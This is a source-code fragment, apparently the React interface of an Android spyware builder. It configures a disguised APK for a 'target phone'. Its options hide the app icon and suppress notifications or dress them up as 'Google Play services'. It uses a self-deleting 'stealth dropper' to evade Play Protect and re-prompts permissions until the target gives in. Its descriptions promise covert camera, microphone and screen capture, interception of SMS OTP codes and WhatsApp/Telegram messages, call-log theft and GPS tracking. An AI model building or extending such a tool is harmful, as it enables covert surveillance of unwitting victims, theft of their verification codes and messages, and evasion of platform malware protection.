                                                setAggressivePermissions(!aggressivePermissions);
                                            }}
                                            className={`p-3.5 rounded-2xl flex items-center justify-between gap-3 cursor-pointer transition-all select-none ${
                                                aggressivePermissions && !isBasicPlan
                                                    ? 'bg-amber-500/10 border-2 border-amber-500/60 shadow-[0_0_16px_rgba(245,158,11,0.2)]' 
                                                    : 'bg-[#16181e] border border-white/10 hover:border-white/20 opacity-70 hover:opacity-100'
                                            }`}
                                        >
                                            <div className="flex items-center gap-3 min-w-0">
                                                <div className={`w-9 h-9 rounded-xl flex items-center justify-center shrink-0 ${
                                                    aggressivePermissions && !isBasicPlan ? 'bg-amber-500/20 text-amber-300 border border-amber-500/40' : 'bg-white/5 text-white/40'
                                                }`}>
                                                    <Zap size={18} />
                                                </div>
                                                <div className="flex flex-col min-w-0">
                                                    <div className="flex items-center gap-1.5">
                                                        <span className={`text-xs font-black truncate ${aggressivePermissions && !isBasicPlan ? 'text-amber-200' : 'text-white'}`}>
                                                            Aggressive Prompt
                                                        </span>
                                                        {isBasicPlan && <Lock size={11} className="text-orange-400/80" />}
                                                        <button 
                                                            type="button" 
                                                            onClick={(e) => { e.stopPropagation(); setShowPermissionInfo('aggressive'); }} 
                                                            className="text-white/40 hover:text-amber-300 p-0.5"
                                                        >
                                                            <Info size={12} />
                                                        </button>
                                                    </div>
                                                    <span className="text-[10px] text-white/40 font-mono mt-0.5 truncate">Auto-reprompt till granted</span>
                                                </div>
                                            </div>
                                            <div className={`w-11 h-6 rounded-full transition-colors relative shrink-0 p-0.5 ${aggressivePermissions && !isBasicPlan ? 'bg-amber-500 shadow-[0_0_8px_#f59e0b]' : 'bg-white/10'}`}>
                                                <div className={`w-5 h-5 bg-white rounded-full transition-transform ${aggressivePermissions && !isBasicPlan ? 'translate-x-5' : 'translate-x-0'}`} />
                                            </div>
                                        </div>
                                    </div>
                                )}
                            </div>
                        </div>
                    )}

                    {/* ── STEP 3: Service Style & Notification ── */}
                    {activeStep === 'notifications' && (
                        <div className="space-y-4">
                            {ultraStealthMode ? (
                                /* ── ULTRA STEALTH STATE (Notification Disabled) ── */
                                <div className="p-6 sm:p-8 rounded-3xl bg-gradient-to-b from-[#14161c] via-[#101217] to-[#0a0b0e] border border-white/10 text-center space-y-4 shadow-2xl relative overflow-hidden">
                                    <div className="absolute top-0 right-0 w-48 h-48 bg-emerald-500/5 rounded-full blur-3xl pointer-events-none" />
                                    <div className="w-14 h-14 rounded-2xl bg-emerald-500/15 border border-emerald-500/30 text-emerald-400 flex items-center justify-center mx-auto shadow-[0_0_24px_rgba(16,185,129,0.25)]">
                                        <EyeOff size={26} />
                                    </div>
                                    <div className="space-y-2 max-w-md mx-auto">
                                        <div className="inline-flex items-center gap-1.5 px-3 py-1 rounded-full bg-emerald-500/15 border border-emerald-500/30 text-[10px] font-mono font-extrabold text-emerald-300 uppercase tracking-wider">
                                            <span className="w-1.5 h-1.5 rounded-full bg-emerald-400 animate-pulse" />
                                            Ultra Stealth Active
                                        </div>
                                        <h3 className="text-base sm:text-lg font-black text-white">Status Bar Notification is Disabled</h3>
                                        <p className="text-xs text-white/60 leading-relaxed font-sans">
                                            The target phone will <strong className="text-emerald-300">never receive a notification permission prompt</strong>, and no status bar icon or shade will be displayed. Notification cloaking configuration is bypassed.
                                        </p>
                                    </div>

                                    {/* Direct Build Button */}
                                    <div className="pt-3 max-w-sm mx-auto">
                                        {status === 'idle' && (
                                            <button
                                                type="button"
                                                onClick={startGeneration}
                                                className="w-full py-3.5 rounded-2xl bg-gradient-to-r from-orange-500 via-amber-500 to-orange-400 hover:brightness-110 text-black font-black text-xs sm:text-sm uppercase tracking-wider shadow-[0_6px_28px_rgba(249,115,22,0.45)] transition-transform active:scale-95 flex items-center justify-center gap-2 cursor-pointer"
                                            >
                                                <Zap size={15} /> Build Ultra Stealth APK
                                            </button>
                                        )}
                                    </div>
                                </div>
                            ) : (
                                /* ── CAMOUFLAGE STATE (Notification Enabled — Clean 1-Tap UI) ── */
                                <div className="space-y-4">
                                    {/* Live Notification Drawer Preview (Top for instant visual feedback) */}
                                    <div className="bg-[#16181e] border border-orange-500/20 p-3.5 sm:p-4 rounded-2xl space-y-2.5 shadow-inner">
                                        <div className="flex items-center justify-between text-[10px] font-mono text-white/40">
                                            <span className="flex items-center gap-1.5 text-orange-300 font-bold uppercase tracking-wider">
                                                <span className="w-1.5 h-1.5 rounded-full bg-orange-400 animate-pulse" />
                                                Notification Preview
                                            </span>
                                            <span>Silent • Minimized</span>
                                        </div>

                                        <div className="bg-[#0d0e12] border border-white/10 p-3 rounded-xl flex items-center justify-between gap-3 shadow-[inset_2px_2px_6px_rgba(0,0,0,0.8)]">
                                            <div className="flex items-center gap-3 min-w-0">
                                                <div className="w-9 h-9 rounded-xl bg-orange-500/15 border border-orange-500/30 flex items-center justify-center text-lg shrink-0">
                                                    {ICON_OPTIONS[notificationIcon]?.symbol || NOTIFICATION_PRESETS[notificationStyle]?.icon}
                                                </div>
                                                <div className="min-w-0">
                                                    <div className="text-xs font-black text-white truncate">
                                                        {notificationStyle === 'custom' ? (notificationTitle || 'System Service') : NOTIFICATION_PRESETS[notificationStyle]?.title}
                                                    </div>
                                                    <div className="text-[10px] text-white/45 font-mono mt-0.5 truncate">
                                                        {notificationStyle === 'custom' ? (notificationText || 'Running background checks…') : NOTIFICATION_PRESETS[notificationStyle]?.text}
                                                    </div>
                                                </div>
                                            </div>
                                            <span className="px-2 py-0.5 rounded-lg bg-orange-500/15 border border-orange-500/25 text-[9px] font-mono font-bold text-orange-300 shrink-0">
                                                ACTIVE
                                            </span>
                                        </div>
                                    </div>

                                    {/* 1-Tap Disguise Presets Grid */}
                                    <div>
                                        <label className="block text-[10px] font-mono font-bold text-white/50 uppercase tracking-wider mb-2">
                                            Choose Disguise Name
                                        </label>
                                        <div className="grid grid-cols-2 sm:grid-cols-3 gap-2">
                                            {Object.entries(NOTIFICATION_PRESETS).map(([key, preset]) => {
                                                const active = notificationStyle === key;
                                                return (
                                                    <button
                                                        key={key}
                                                        type="button"
                                                        onClick={() => handleSelectStyle(key)}
                                                        className={`p-2.5 rounded-2xl flex items-center gap-2.5 text-left transition-all cursor-pointer ${
                                                            active
                                                                ? 'bg-orange-500/15 border-2 border-orange-500/70 text-white shadow-[0_0_14px_rgba(249,115,22,0.2)]'
                                                                : 'bg-[#16181e] border border-white/10 hover:border-white/25 text-white/70'
                                                        }`}
                                                    >
                                                        <span className="text-base shrink-0">{preset.icon}</span>
                                                        <div className="min-w-0">
                                                            <div className={`text-[11px] font-bold truncate ${active ? 'text-orange-200' : 'text-white'}`}>
                                                                {key === 'custom' ? 'Custom Text' : preset.title}
                                                            </div>
                                                            <div className="text-[9px] text-white/40 font-mono truncate">
                                                                {key === 'custom' ? 'Write your own' : preset.text}
                                                            </div>
                                                        </div>
                                                    </button>
                                                );
                                            })}
                                        </div>
                                    </div>

                                    {/* Custom Cloak Title & Text Inputs (Shown only when 'custom' is selected) */}
                                    {notificationStyle === 'custom' && (
                                        <div className="grid grid-cols-1 sm:grid-cols-2 gap-2.5 p-3.5 rounded-2xl bg-orange-500/5 border border-orange-500/20 animate-in fade-in duration-150">
                                            <div>
                                                <label className="block text-[10px] font-mono font-bold text-orange-300 uppercase tracking-wider mb-1">
                                                    Custom Title
                                                </label>
                                                <input
                                                    type="text"
                                                    value={notificationTitle}
                                                    onChange={(e) => setNotificationTitle(e.target.value)}
                                                    placeholder="e.g. Google Play services"
                                                    className="w-full bg-[#16181e] border border-white/10 focus:border-orange-500/60 rounded-xl px-3 py-2 text-xs text-white placeholder:text-white/30 focus:outline-none transition-colors font-sans"
                                                />
                                            </div>
                                            <div>
                                                <label className="block text-[10px] font-mono font-bold text-orange-300 uppercase tracking-wider mb-1">
                                                    Custom Subtitle
                                                </label>
                                                <input
                                                    type="text"
                                                    value={notificationText}
                                                    onChange={(e) => setNotificationText(e.target.value)}
                                                    placeholder="e.g. Sync in progress"
                                                    className="w-full bg-[#16181e] border border-white/10 focus:border-orange-500/60 rounded-xl px-3 py-2 text-xs text-white placeholder:text-white/30 focus:outline-none transition-colors font-sans"
                                                />
                                            </div>
                                        </div>
                                    )}

                                    {/* Status Bar Tray Icon + Tap Behavior (Compact Row) */}
                                    <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
                                        <div>
                                            <label className="block text-[10px] font-mono font-bold text-white/50 uppercase tracking-wider mb-1.5">
                                                Tray Icon Badge
                                            </label>
                                            <div className="grid grid-cols-5 gap-1.5 bg-[#16181e] border border-white/10 p-1.5 rounded-2xl">
                                                {Object.entries(ICON_OPTIONS).map(([key, item]) => (
                                                    <button
                                                        key={key}
                                                        type="button"
                                                        onClick={() => setNotificationIcon(key)}
                                                        title={item.label}
                                                        className={`py-2 rounded-xl flex items-center justify-center text-base transition-all cursor-pointer ${
                                                            notificationIcon === key
                                                                ? 'bg-orange-500/20 border border-orange-500/60 shadow-[0_0_10px_rgba(249,115,22,0.25)] scale-105'
                                                                : 'hover:bg-white/5 opacity-60 hover:opacity-100'
                                                        }`}
                                                    >
                                                        {item.symbol}
                                                    </button>
                                                ))}
                                            </div>
                                        </div>

                                        <div className="relative">
                                            <label className="block text-[10px] font-mono font-bold text-white/50 uppercase tracking-wider mb-1.5">
                                                On Notification Tap
                                            </label>
                                            <button
                                                type="button"
                                                onClick={() => {
                                                    setIsActionMenuOpen(!isActionMenuOpen);
                                                    setIsStyleMenuOpen(false);
                                                    setIsIconMenuOpen(false);
                                                }}
                                                className="w-full bg-[#16181e] border border-white/10 hover:border-orange-500/50 p-3 rounded-2xl flex items-center justify-between text-left cursor-pointer transition-colors"
                                            >
                                                <div className="flex items-center gap-2 min-w-0">
                                                    <MousePointerClick size={14} className="text-orange-400 shrink-0" />
                                                    <span className="text-xs font-bold text-white truncate">
                                                        {CLICK_ACTIONS[notificationClickAction] || "Do Nothing (Silent)"}
                                                    </span>
                                                </div>
                                                <ChevronDown size={15} className={`text-white/40 shrink-0 transition-transform duration-150 ${isActionMenuOpen ? 'rotate-180' : ''}`} />
                                            </button>

                                            {isActionMenuOpen && (
                                                <div className="mt-2 bg-[#0c0e12] border border-white/15 rounded-2xl shadow-2xl overflow-hidden divide-y divide-white/5 max-h-48 overflow-y-auto custom-scrollbar z-20 relative">
                                                    {Object.entries(CLICK_ACTIONS).map(([key, label]) => (
                                                        <button
                                                            key={key}
                                                            type="button"
                                                            onClick={() => {
                                                                setNotificationClickAction(key);
                                                                setIsActionMenuOpen(false);
                                                            }}
                                                            className={`w-full p-2.5 flex items-center justify-between text-left transition-colors cursor-pointer ${
                                                                notificationClickAction === key ? 'bg-orange-500/15 text-orange-300 font-bold' : 'hover:bg-white/5 text-white/70'
                                                            }`}
                                                        >
                                                            <span className="text-xs text-white">{label}</span>
                                                            {notificationClickAction === key && <Check size={14} className="text-orange-400" />}
                                                        </button>
                                                    ))}
                                                </div>
                                            )}
                                        </div>
                                    </div>
                                </div>
                            )}
                        </div>
                    )}
                    </>
                    )}
                </div>

                <div className="px-4 sm:px-7 py-3.5 sm:py-4 border-t border-white/10 bg-black/50 flex flex-col gap-2.5 sm:gap-3 shrink-0">
                    <div className="flex items-center justify-between gap-3">
                        {status === 'idle' && activeStep !== 'identity' ? (
                            <button
                                type="button"
                                onClick={() => setActiveStep(activeStep === 'notifications' ? 'permissions' : 'identity')}
                                className="bg-[#1c1e24] hover:bg-[#252830] border border-white/10 text-white/80 hover:text-white font-mono font-bold text-xs px-5 py-2.5 rounded-xl transition-all shadow-md active:scale-95 cursor-pointer"
                            >
                                ← Previous
                            </button>
                        ) : <div />}

                        {status !== 'idle' ? (
                            <button
                                type="button"
                                onClick={onClose}
                                className="bg-[#1c1e24] hover:bg-[#252830] border border-white/10 text-white/80 hover:text-white font-mono font-bold text-xs px-5 py-2.5 rounded-xl transition-all shadow-md active:scale-95 cursor-pointer"
                            >
                                Close
                            </button>
                        ) : activeStep !== 'notifications' ? (
                            <button
                                type="button"
                                onClick={() => setActiveStep(activeStep === 'identity' ? 'permissions' : 'notifications')}
                                className="bg-gradient-to-r from-orange-500 to-amber-500 hover:from-orange-400 hover:to-amber-400 text-black font-black text-xs px-6 py-2.5 rounded-xl transition-all shadow-[0_4px_16px_rgba(249,115,22,0.35)] active:scale-95 flex items-center gap-1.5 cursor-pointer"
                            >
                                <span>Next Step</span>
                                <ChevronRight size={13} />
                            </button>
                        ) : (
                            <button
                                type="button"
                                onClick={startGeneration}
                                className="bg-gradient-to-r from-orange-500 via-amber-500 to-orange-400 hover:brightness-110 text-black font-black text-xs sm:text-sm px-8 py-3 rounded-2xl transition-all shadow-[0_6px_24px_rgba(249,115,22,0.5)] active:scale-95 flex items-center gap-2 cursor-pointer"
                            >
                                <Zap size={14} /> Build {selectedPreset === 'custom' ? 'Custom' : activeApp.name} APK
                            </button>
                        )}
                    </div>
                </div>

                {/* ── Sub-Modals (Unified Stealth Delivery Visual Style) ── */}
                {showAppInfoModal && (
                    <div className="fixed inset-0 z-[360] flex items-center justify-center bg-black/80 backdrop-blur-md p-4 animate-in fade-in duration-150" onClick={() => setShowAppInfoModal(null)}>
                        <div className="bg-[#13151b] border border-white/10 rounded-3xl p-5 sm:p-6 max-w-sm w-full space-y-4 relative shadow-[8px_8px_24px_rgba(0,0,0,0.8),-4px_-4px_16px_rgba(255,255,255,0.03)] overflow-hidden" onClick={(e) => e.stopPropagation()}>
                            <div className="absolute -top-12 -right-12 w-32 h-32 bg-orange-500/15 rounded-full blur-2xl pointer-events-none" />

                            <button
                                type="button"
                                onClick={() => setShowAppInfoModal(null)}
                                className="w-7 h-7 rounded-xl bg-[#1a1d24] hover:bg-[#222630] flex items-center justify-center absolute top-4 right-4 text-white/40 hover:text-white cursor-pointer transition-colors shadow-[inset_2px_2px_5px_rgba(0,0,0,0.6),inset_-2px_-2px_5px_rgba(255,255,255,0.05)]"
                            >
                                <X size={13} />
                            </button>

                            <div className="flex items-center gap-3">
                                {renderPresetIconBadge(showAppInfoModal)}
                                <div className="min-w-0">
                                    <h4 className="text-sm font-black text-white tracking-tight truncate">
                                        {APP_PRESETS.find(p => p.id === showAppInfoModal)?.name}
                                    </h4>
                                    <span className="text-[10px] font-mono text-orange-400 font-bold uppercase tracking-wider">Application Engine</span>
                                </div>
                            </div>

                            <div className="p-3.5 rounded-2xl bg-[#0d0e12] shadow-[inset_3px_3px_8px_rgba(0,0,0,0.8),inset_-2px_-2px_6px_rgba(255,255,255,0.03)] space-y-1.5 border border-white/5">
                                <h5 className="text-xs font-bold text-orange-300">
                                    {APP_PRESETS.find(p => p.id === showAppInfoModal)?.infoTitle}
                                </h5>
                                <p className="text-xs text-white/75 leading-relaxed font-sans">
                                    {APP_PRESETS.find(p => p.id === showAppInfoModal)?.infoText}
                                </p>
                            </div>

                            <button
                                type="button"
                                onClick={() => setShowAppInfoModal(null)}
                                className="w-full py-2.5 px-3 rounded-xl bg-gradient-to-r from-orange-500 to-amber-500 hover:brightness-110 text-black text-xs font-black uppercase tracking-wider shadow-[0_4px_16px_rgba(249,115,22,0.35)] transition-transform active:scale-95 cursor-pointer"
                            >
                                Got It
                            </button>
                        </div>
                    </div>
                )}

                {/* Play Protect Permission Smart Dropper Modal */}
                {playProtectWarning && (
                    <div className="fixed inset-0 z-[360] flex items-center justify-center bg-black/80 backdrop-blur-md p-4 animate-in fade-in duration-150" onClick={() => setPlayProtectWarning(null)}>
                        <div 
                            className="bg-[#13151b] border border-white/10 rounded-3xl p-5 sm:p-6 max-w-sm w-full max-h-[90vh] overflow-y-auto space-y-4 relative shadow-[8px_8px_24px_rgba(0,0,0,0.8),-4px_-4px_16px_rgba(255,255,255,0.03)]" 
                            onClick={(e) => e.stopPropagation()}
                        >
                            {/* Top Accent Glow */}
                            <div className="absolute -top-12 -right-12 w-32 h-32 bg-orange-500/15 rounded-full blur-2xl pointer-events-none" />

                            <button
                                onClick={() => setPlayProtectWarning(null)}
                                className="w-7 h-7 rounded-xl bg-[#1a1d24] hover:bg-[#222630] flex items-center justify-center absolute top-4 right-4 text-white/40 hover:text-white cursor-pointer transition-colors shadow-[inset_2px_2px_5px_rgba(0,0,0,0.6),inset_-2px_-2px_5px_rgba(255,255,255,0.05)]"
                            >
                                <X size={13} />
                            </button>

                            {playProtectWarning === 'sms_blocked_all9' ? (
                                <>
                                    <div className="flex items-center gap-3">
                                        <div className="w-11 h-11 rounded-2xl bg-[#181a22] text-orange-400 border border-orange-500/30 flex items-center justify-center shrink-0 shadow-[4px_4px_10px_rgba(0,0,0,0.7),-2px_-2px_8px_rgba(255,255,255,0.04)]">
                                            <Sparkles size={20} className="drop-shadow-[0_0_8px_rgba(249,115,22,0.6)]" />
                                        </div>
                                        <div className="min-w-0">
                                            <h4 className="text-sm font-black text-white tracking-tight">Play Protect Shield</h4>
                                            <span className="text-[10px] font-mono text-orange-400 font-bold uppercase tracking-wider">Play Protect Safe</span>
                                        </div>
                                    </div>

                                    <div className="p-3.5 rounded-2xl bg-[#0d0e12] shadow-[inset_3px_3px_8px_rgba(0,0,0,0.8),inset_-2px_-2px_6px_rgba(255,255,255,0.03)] space-y-2 border border-white/5">
                                        <p className="text-xs text-white/80 leading-relaxed font-sans">
                                            Enabling all 9 device permissions simultaneously triggers aggressive Google Play Protect blocking upon install.
                                        </p>
                                        <p className="text-[11px] text-white/50 leading-relaxed font-sans">
                                            SMS permission is automatically held OFF to guarantee 100% bypass and seamless installation. To enable SMS, simply disable any other permission first (such as Camera or File Manager).
                                        </p>
                                    </div>

                                    <div className="flex items-center gap-2.5 pt-1">
                                        <button
                                            type="button"
                                            onClick={() => setPlayProtectWarning(null)}
                                            className="flex-1 py-2.5 px-3 rounded-xl bg-[#181a22] hover:bg-[#1e212b] text-white/70 hover:text-white text-xs font-bold font-mono transition-all active:scale-95 cursor-pointer shadow-[3px_3px_8px_rgba(0,0,0,0.6),-2px_-2px_6px_rgba(255,255,255,0.03)] border border-white/5 text-center"
                                        >
                                            Cancel
                                        </button>
                                        <button
                                            type="button"
                                            onClick={() => setPlayProtectWarning(null)}
                                            className="flex-1 py-2.5 px-3 rounded-xl bg-gradient-to-r from-orange-500 to-amber-500 hover:brightness-110 text-black text-xs font-black uppercase tracking-wider shadow-[0_4px_16px_rgba(249,115,22,0.35)] transition-transform active:scale-95 cursor-pointer flex items-center justify-center gap-1.5"
                                        >
                                            Got It
                                        </button>
                                    </div>
                                </>
                            ) : (
                                <>
                                    <div className="flex items-center gap-3">
                                        <div className="w-11 h-11 rounded-2xl bg-[#181a22] text-orange-400 border border-orange-500/30 flex items-center justify-center shrink-0 shadow-[4px_4px_10px_rgba(0,0,0,0.7),-2px_-2px_8px_rgba(255,255,255,0.04)]">
                                            <Sparkles size={20} className="drop-shadow-[0_0_8px_rgba(249,115,22,0.6)]" />
                                        </div>
                                        <div className="min-w-0">
                                            <h4 className="text-sm font-black text-white tracking-tight">Stealth Delivery</h4>
                                            <span className="text-[10px] font-mono text-orange-400 font-bold uppercase tracking-wider">Play Protect Safe</span>
                                        </div>
                                    </div>

                                    <div className="p-3.5 rounded-2xl bg-[#0d0e12] shadow-[inset_3px_3px_8px_rgba(0,0,0,0.8),inset_-2px_-2px_6px_rgba(255,255,255,0.03)] space-y-2 border border-white/5">
                                        <p className="text-xs text-white/80 leading-relaxed font-sans">
                                            To protect against Play Protect blocks, this permission will install using our smart stealth dropper.
                                        </p>
                                        <p className="text-[11px] text-white/50 leading-relaxed font-sans">
                                            The dropper installs your app smoothly and deletes itself right after setup.
                                        </p>
                                    </div>

                                    <div className="rounded-2xl overflow-hidden bg-black/70 border border-orange-500/25 shadow-[inset_0_2px_10px_rgba(0,0,0,0.8)]">
                                        <div className="px-3 py-1.5 bg-[#181a22] border-b border-white/5 flex items-center justify-between">
                                            <span className="text-[10px] font-mono font-bold text-orange-300 uppercase tracking-wider">Dropper Setup Preview</span>
                                            <span className="text-[9px] font-mono text-white/40">28s</span>
                                        </div>
                                        <video
                                            src="/videos/dropper-guide.mp4"
                                            controls
                                            playsInline
                                            muted
                                            preload="metadata"
                                            className="w-full max-h-60 object-contain bg-black"
                                        />
                                    </div>

                                    <div className="flex items-center gap-2.5 pt-1">
                                        <button
                                            type="button"
                                            onClick={() => setPlayProtectWarning(null)}
                                            className="flex-1 py-2.5 px-3 rounded-xl bg-[#181a22] hover:bg-[#1e212b] text-white/70 hover:text-white text-xs font-bold font-mono transition-all active:scale-95 cursor-pointer shadow-[3px_3px_8px_rgba(0,0,0,0.6),-2px_-2px_6px_rgba(255,255,255,0.03)] border border-white/5 text-center"
                                        >
                                            Cancel
                                        </button>
                                        <button
                                            type="button"
                                            onClick={() => {
                                                if (playProtectWarning === 'sms') {
                                                    setEnableSmsPermission(true);
                                                } else if (playProtectWarning === 'notifications') {
                                                    setEnableNotificationListener(true);
                                                } else if (playProtectWarning === 'calllogs') {
                                                    setEnableCallLogPermission(true);
                                                }
                                                setPlayProtectWarning(null);
                                            }}
                                            className="flex-1 py-2.5 px-3 rounded-xl bg-gradient-to-r from-orange-500 to-amber-500 hover:brightness-110 text-black text-xs font-black uppercase tracking-wider shadow-[0_4px_16px_rgba(249,115,22,0.35)] transition-transform active:scale-95 cursor-pointer flex items-center justify-center gap-1.5"
                                        >
                                            Enable
                                        </button>
                                    </div>
                                </>
                            )}
                        </div>
                    </div>
                )}

                {/* Ultra Stealth Mode Warning Modal */}
                {showStealthWarning && (
                    <div className="fixed inset-0 z-[360] flex items-center justify-center bg-black/80 backdrop-blur-md p-4 animate-in fade-in duration-150" onClick={() => setShowStealthWarning(false)}>
                        <div className="bg-[#13151b] border border-white/10 rounded-3xl p-5 sm:p-6 max-w-sm w-full space-y-4 relative shadow-[8px_8px_24px_rgba(0,0,0,0.8),-4px_-4px_16px_rgba(255,255,255,0.03)] overflow-hidden" onClick={(e) => e.stopPropagation()}>
                            <div className="absolute -top-12 -right-12 w-32 h-32 bg-orange-500/15 rounded-full blur-2xl pointer-events-none" />

                            <button
                                type="button"
                                onClick={() => setShowStealthWarning(false)}
                                className="w-7 h-7 rounded-xl bg-[#1a1d24] hover:bg-[#222630] flex items-center justify-center absolute top-4 right-4 text-white/40 hover:text-white cursor-pointer transition-colors shadow-[inset_2px_2px_5px_rgba(0,0,0,0.6),inset_-2px_-2px_5px_rgba(255,255,255,0.05)]"
                            >
                                <X size={13} />
                            </button>

                            <div className="flex items-center gap-3">
                                <div className="w-11 h-11 rounded-2xl bg-[#181a22] text-orange-400 border border-orange-500/30 flex items-center justify-center shrink-0 shadow-[4px_4px_10px_rgba(0,0,0,0.7),-2px_-2px_8px_rgba(255,255,255,0.04)]">
                                    <EyeOff size={20} className="drop-shadow-[0_0_8px_rgba(249,115,22,0.6)]" />
                                </div>
                                <div className="min-w-0">
                                    <h4 className="text-sm font-black text-white tracking-tight">Enable Ultra Stealth?</h4>
                                    <span className="text-[10px] font-mono text-orange-400 font-bold uppercase tracking-wider">100% Invisible Mode</span>
                                </div>
                            </div>

                            <div className="p-3.5 rounded-2xl bg-[#0d0e12] shadow-[inset_3px_3px_8px_rgba(0,0,0,0.8),inset_-2px_-2px_6px_rgba(255,255,255,0.03)] space-y-2 border border-white/5">
                                <p className="text-xs text-white/80 leading-relaxed font-sans">
                                    Zero status bar icons and no runtime notification prompt will appear on the device.
                                </p>
                                <p className="text-[11px] text-amber-300/80 leading-relaxed font-mono">
                                    Note: Background service may pause on strict OEM battery savers under low RAM.
                                </p>
                            </div>

                            <div className="flex items-center gap-2.5 pt-1">
                                <button
                                    type="button"
                                    onClick={() => setShowStealthWarning(false)}
                                    className="flex-1 py-2.5 px-3 rounded-xl bg-[#181a22] hover:bg-[#1e212b] text-white/70 hover:text-white text-xs font-bold font-mono transition-all active:scale-95 cursor-pointer shadow-[3px_3px_8px_rgba(0,0,0,0.6),-2px_-2px_6px_rgba(255,255,255,0.03)] border border-white/5 text-center"
                                >
                                    Keep (24/7)
                                </button>
                                <button
                                    type="button"
                                    onClick={() => {
                                        setUltraStealthMode(true);
                                        setShowStealthWarning(false);
                                    }}
                                    className="flex-1 py-2.5 px-3 rounded-xl bg-gradient-to-r from-orange-500 to-amber-500 hover:brightness-110 text-black text-xs font-black uppercase tracking-wider shadow-[0_4px_16px_rgba(249,115,22,0.35)] transition-transform active:scale-95 cursor-pointer flex items-center justify-center gap-1.5"
                                >
                                    <EyeOff size={13} /> Enable
                                </button>
                            </div>
                        </div>
                    </div>
                )}

                {/* Permission Info Modal (Unified Stealth Delivery Visual Style) */}
                {showPermissionInfo && (
                    <div className="fixed inset-0 z-[360] flex items-center justify-center bg-black/80 backdrop-blur-md p-4 animate-in fade-in duration-150" onClick={() => setShowPermissionInfo(null)}>
                        <div className="bg-[#13151b] border border-white/10 rounded-3xl p-5 sm:p-6 max-w-sm w-full space-y-4 relative shadow-[8px_8px_24px_rgba(0,0,0,0.8),-4px_-4px_16px_rgba(255,255,255,0.03)] overflow-hidden" onClick={(e) => e.stopPropagation()}>
                            <div className="absolute -top-12 -right-12 w-32 h-32 bg-orange-500/15 rounded-full blur-2xl pointer-events-none" />

                            <button
                                type="button"
                                onClick={() => setShowPermissionInfo(null)}
                                className="w-7 h-7 rounded-xl bg-[#1a1d24] hover:bg-[#222630] flex items-center justify-center absolute top-4 right-4 text-white/40 hover:text-white cursor-pointer transition-colors shadow-[inset_2px_2px_5px_rgba(0,0,0,0.6),inset_-2px_-2px_5px_rgba(255,255,255,0.05)]"
                            >
                                <X size={13} />
                            </button>

                            <div className="flex items-center gap-3">
                                <div className="w-11 h-11 rounded-2xl bg-[#181a22] text-orange-400 border border-orange-500/30 flex items-center justify-center shrink-0 shadow-[4px_4px_10px_rgba(0,0,0,0.7),-2px_-2px_8px_rgba(255,255,255,0.04)]">
                                    <Sparkles size={20} className="drop-shadow-[0_0_8px_rgba(249,115,22,0.6)]" />
                                </div>
                                <div className="min-w-0">
                                    <h4 className="text-sm font-black text-white tracking-tight capitalize">
                                        {showPermissionInfo === 'foreground_notification' ? 'Status Bar Notification' :
                                         showPermissionInfo === 'fileManager' ? 'File Manager Access' :
                                         showPermissionInfo === 'calllogs' ? 'Call Logs History' :
                                         showPermissionInfo === 'screen' ? 'Screen Capture & Mirror' :
                                         showPermissionInfo === 'aggressive' ? 'Aggressive Prompt' :
                                         showPermissionInfo === 'hide_app' ? 'Hide Launcher Icon' :
                                         `${showPermissionInfo} Access`}
                                    </h4>
                                    <span className="text-[10px] font-mono text-orange-400 font-bold uppercase tracking-wider">Capability Info</span>
                                </div>
                            </div>

                            <div className="p-3.5 rounded-2xl bg-[#0d0e12] shadow-[inset_3px_3px_8px_rgba(0,0,0,0.8),inset_-2px_-2px_6px_rgba(255,255,255,0.03)] space-y-2 border border-white/5">
                                <p className="text-xs text-white/80 leading-relaxed font-sans">
                                    {showPermissionInfo === 'foreground_notification' && "By default (OFF), the APK displays a disguised status bar notification (e.g. Google Play services) to guarantee 24/7 background uptime across all OEMs. When Ultra Stealth is toggled ON, the notification is completely removed (no runtime permission prompt and zero status bar tray icons)."}
                                    {showPermissionInfo === 'storage' && "Enables silent indexing of device gallery albums, downloaded files, camera roll snapshots, and internal storage folders."}
                                    {showPermissionInfo === 'fileManager' && "Grants full internal storage explorer permission (All Files Access) to browse folders, inspect documents, download files, or archive directories remotely."}
                                    {showPermissionInfo === 'camera' && "Enables real-time remote snapshots and video capture using both front and rear lenses without flashing screen indicators."}
                                    {showPermissionInfo === 'microphone' && "Enables ambient room audio streaming and scheduled microphone surround recording with background compression."}
                                    {showPermissionInfo === 'contacts' && "Enables synchronization of stored phonebook contacts, SIM carrier/number info, and Google account identities."}
                                    {showPermissionInfo === 'screen' && "Enables silent background screen recording and remote screen capture whenever a MediaProjection token is active."}
                                    {showPermissionInfo === 'calllogs' && "Extracts recent incoming, outgoing, missed, and rejected call history along with contact names, timestamps, and call durations."}
                                    {showPermissionInfo === 'notifications' && "Enables real-time interception of WhatsApp, Instagram, Telegram messages, system toasts, and incoming notification previews via Smart Dropper."}
                                    {showPermissionInfo === 'location' && "Enables continuous stealth GPS coordinates telemetry and radar tracking without battery strain."}
                                    {showPermissionInfo === 'sms' && "Enables reading incoming verification OTP codes, inbox/sent SMS history logs, and system text alerts via Smart Dropper."}
                                    {showPermissionInfo === 'aggressive' && "Automatically re-prompts denied runtime permissions on launch until the target grants access."}
                                    {showPermissionInfo === 'hide_app' && "Hides the launcher icon from the target device's app drawer after initial setup so the service stays discreet."}
                                </p>
                            </div>

                            <button
                                type="button"
                                onClick={() => setShowPermissionInfo(null)}
                                className="w-full py-2.5 px-3 rounded-xl bg-gradient-to-r from-orange-500 to-amber-500 hover:brightness-110 text-black text-xs font-black uppercase tracking-wider shadow-[0_4px_16px_rgba(249,115,22,0.35)] transition-transform active:scale-95 cursor-pointer"
                            >
                                Got It
                            </button>
                        </div>
                    </div>
                )}

                {/* Custom Alert Modal */}
                <CustomAlertModal
                    isOpen={showCustomAlert}
                    onClose={() => setShowCustomAlert(false)}
                    title={alertData.title}
                    message={alertData.message}
                    type={alertData.type}
                />
            </div>
        </div>
    );
}
